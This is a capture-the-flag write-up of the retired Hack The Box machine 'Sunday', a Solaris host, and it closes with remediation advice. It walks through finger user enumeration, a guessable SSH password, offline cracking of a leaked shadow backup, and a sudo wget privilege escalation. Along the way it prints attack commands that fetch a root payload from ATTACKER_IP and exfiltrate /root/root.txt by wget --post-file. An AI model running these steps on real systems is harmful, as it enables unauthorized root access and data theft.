---
title: Sunday
difficulty: Easy
os: Other
retired: 2018-09-29
techniques:
  - Finger user enumeration
  - Weak SSH password (box name)
  - World-readable shadow backup
  - sha256crypt cracking
  - sudo wget abuse (GTFOBins)
  - Overwriting a root-run file (race)
summary: Finger enumeration reveals a user whose SSH password is the box name, a world-readable shadow backup cracks a second user, and sudo wget overwrites a root-run file for root.
---

Solved in December 2026, in Guided Mode. The machine runs Oracle Solaris 11.4, so a lot of Linux reflexes (tool locations, finger behaviour) do not carry over cleanly.

> **TL;DR:** The finger service on port 79 leaks local users, and brute forcing names with finger-user-enum surfaces `sunny`. His SSH password turns out to be the box’s own name, which gets a foothold on the non-standard port 22022. A world-readable `/backup/shadow.backup` holds `sammy`’s SHA-256 crypt hash, which John cracks offline. `sammy` can run `sudo wget` as root, and `sunny` can run a root-owned `/root/troll` as root. Writing a shell into `troll` with root-wget and executing it as `sunny` gives root, with one twist: something on the box keeps restoring `troll`, so the last step is a race.

---

## 1. Enumeration

```bash
# full TCP sweep
sudo nmap -p- --min-rate 1000 -oN allports.txt TARGET_IP
```

```plaintext
79/tcp    open  finger
111/tcp   open  rpcbind
515/tcp   open  printer
6787/tcp  open  smc-admin
22022/tcp open  unknown
```

Before this I tried `masscan`, but it hung at exit inside my VM and left an empty results file, so I moved on to nmap.

Two things in that list set the direction. First, **finger on 79** exists to hand out information about users, and Guided Mode pointed me at it too. Second, **nothing answers on 22, but 22022 is open**. It was the only port nmap listed as `unknown`, and the number looks like a moved SSH port. At this point that was only a suspicion.

---

## 2. Finger enumeration

finger is an old protocol that answers questions about users on a system: login name, terminal, idle time, last login. Two early attempts were dead ends worth recording:

- Querying the host with no user returned `No one logged on`. Nobody was active at that moment.
- Looping that query for a few minutes caught nothing. On this box users do not cycle in and out, so waiting is pointless.

The next move is to guess usernames. `finger-user-enum` does that, and its README says it is made mainly for the default Solaris finger service:

```bash
git clone https://github.com/pentestmonkey/finger-user-enum.git
cd finger-user-enum
chmod +x finger-user-enum.pl
./finger-user-enum.pl -m 500 -U /usr/share/seclists/Usernames/Names/names.txt -t TARGET_IP | tee enum.txt
```

The `-m` sets the number of worker processes. At the default of 5 the scan crawled. I first tried to raise it with `-w`, which isn’t an option in this tool. With `-m 500` it went through 10735 names in 81 seconds.

It reported 11 results, and most of them are noise. Three lines show the difference:

```plaintext
dee dee@TARGET_IP: Login       Name               TTY         Idle    When    Where..dee                   ???..dee                   ???..
root@TARGET_IP: root     Super-User            console      <Dec  7, 2023>..
sunny@TARGET_IP: sunny           ???            ssh          <Apr 13, 2022> ...
```

A name with a space in it is looked up as two users, and the `???` answers still count as a hit. Other hits are built-in system accounts with an empty login date (`< .  .  .  . >`). Only `root` and `sunny` have a terminal and a real login date.

`sunny` last logged in over `ssh`. That fits my suspicion about 22022, so this is the account to try there.

---

## 3. Foothold: weak SSH password

I didn’t guess the password on my own. A Guided Mode hint says that on older Hack The Box machines it’s worth trying the name of the box, and `sunny`’s password is exactly that, in lowercase. The login also confirmed that 22022 is SSH:

```bash
ssh sunny@TARGET_IP -p 22022
```

→ **User shell as `sunny`.**

---

## 4. Lateral movement: sunny to sammy

`user.txt` sits in `/home/sammy` and `sunny` cannot read it, so the flag belongs to `sammy`. I need to become him. Two things stood out while looking around:

```bash
sudo -l
ls -la /backup
```

`sudo -l` showed `sunny` may run `(root) NOPASSWD: /root/troll`, which I kept for later. And `/backup` is not a standard Solaris directory, which is exactly why it is worth opening. Inside is `shadow.backup`, world-readable:

```bash
cat /backup/shadow.backup
```

It holds the password hashes of `sammy` and `sunny`. The `$5$` prefix identifies them as SHA-256 crypt.

A hash can’t be reversed, but it can be cracked offline, so I copied only `sammy`’s line to my own machine. A mistake worth writing down bit me here: the hash is full of `$` characters, and in double quotes bash treats `$5`, `$Ebkn8jlK` and so on as empty variables, which mangles it. Single quotes stop that:

```bash
echo 'sammy:$5$Ebkn8jlK$i6SSPa0...' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

John recovered `sammy`’s password. Since I already had a shell on the box, the simplest switch is `su`:

```bash
su sammy
```

→ **Shell as `sammy`.** `user.txt` is in his home.

---

## 5. Privilege escalation: sudo wget

As `sammy` I checked the sudo rights again:

```bash
sudo -l
```

```plaintext
(root) NOPASSWD: /usr/bin/wget
```

My first idea was a reverse shell, but I didn’t need one. What matters is that `wget` itself runs as root, so it can write to any file on the system. The other half is the sudo right from earlier: `sunny` can execute `/root/troll` as root. So `sammy` overwrites `troll` with a shell, and `sunny` runs it.

Two details make it work:

- `wget` downloads from a URL and saves to the path given with `-O`, so I host the payload on my own machine and pull it onto the target.
- `/root/troll` already exists and is executable. Overwriting its contents with `-O` keeps that execute bit, where a brand new file would not have it.

Payload `troll`:

```bash
#!/bin/bash
/bin/bash
```

The first version I wrote was `./bin/bash`, a relative path to a file that does not exist. It has to be the absolute `/bin/bash`.

Serve it from my own machine:

```bash
python3 -m http.server 4343
```

Overwrite as root from the `sammy` session:

```bash
sudo wget http://ATTACKER_IP:4343/troll -O /root/troll
```

Trigger from the `sunny` session:

```bash
sudo /root/troll
```

The first runs printed `testing` and `uid=0(root)`, then dropped me back to a `sunny` prompt. That is the **original** troll, not my payload: something on the box keeps restoring `/root/troll`, so my overwrite was gone before I could execute it. I didn’t look into what restores it. The fix is to win the race by looping the trigger in the `sunny` session while the overwrite is pushed from `sammy`:

```bash
while true; do sudo /root/troll; done
```

As soon as one pass of the loop runs before the file is restored, it starts my `/bin/bash` as root.

→ **Root.**

### The path I didn’t take

Guided Mode calls overwriting `troll` the intended way, and then points at other `wget` options. One is `--post-file`, which GTFOBins uses to send out a file that only root can read:

```bash
sudo wget --post-file=/root/root.txt http://ATTACKER_IP:PORT
```

I didn’t run this one. It needs a listener on my side and skips the race, but it only reads a file and doesn’t give a shell.

---

## 6. How I would fix it

- **Remove or lock the finger service.** Handing out valid usernames to anyone who asks is a free head start for an attacker.
- **Forbid guessable passwords.** A password equal to the hostname should never be accepted. That alone would have stopped the SSH login as `sunny`.
- **Protect backups like the originals.** A copy of the shadow file needs the same permissions as the real one. Then `sunny` could not have read `sammy`’s hash.
- **Scope sudo tightly.** Letting a user run a general-purpose tool like `wget` as root with NOPASSWD is effectively granting root, because such a tool can read and write arbitrary files. Grant the one specific action needed instead.

---

## What I learned

- **Read enumeration output critically.** A tool’s “hit” only means the answer didn’t look like an error. Here 11 hits came down to two accounts that had really logged in.
- **Shell metacharacters bite.** A `$5$...` hash saved under double quotes is partly eaten by bash variable expansion. Single quotes or an editor fix it, and the same reflex protects passwords and tokens.
- **sudo on a file tool is sudo on the system.** A program that can read or write any file as root is as good as a root shell, so GTFOBins is the first place to check after `sudo -l`.
- **Biggest takeaway:** root came from chaining two individually weak sudo rights (write as root, execute as root) and beating the reset with a loop.

---

*Flags omitted: public writeup of a retired machine.*
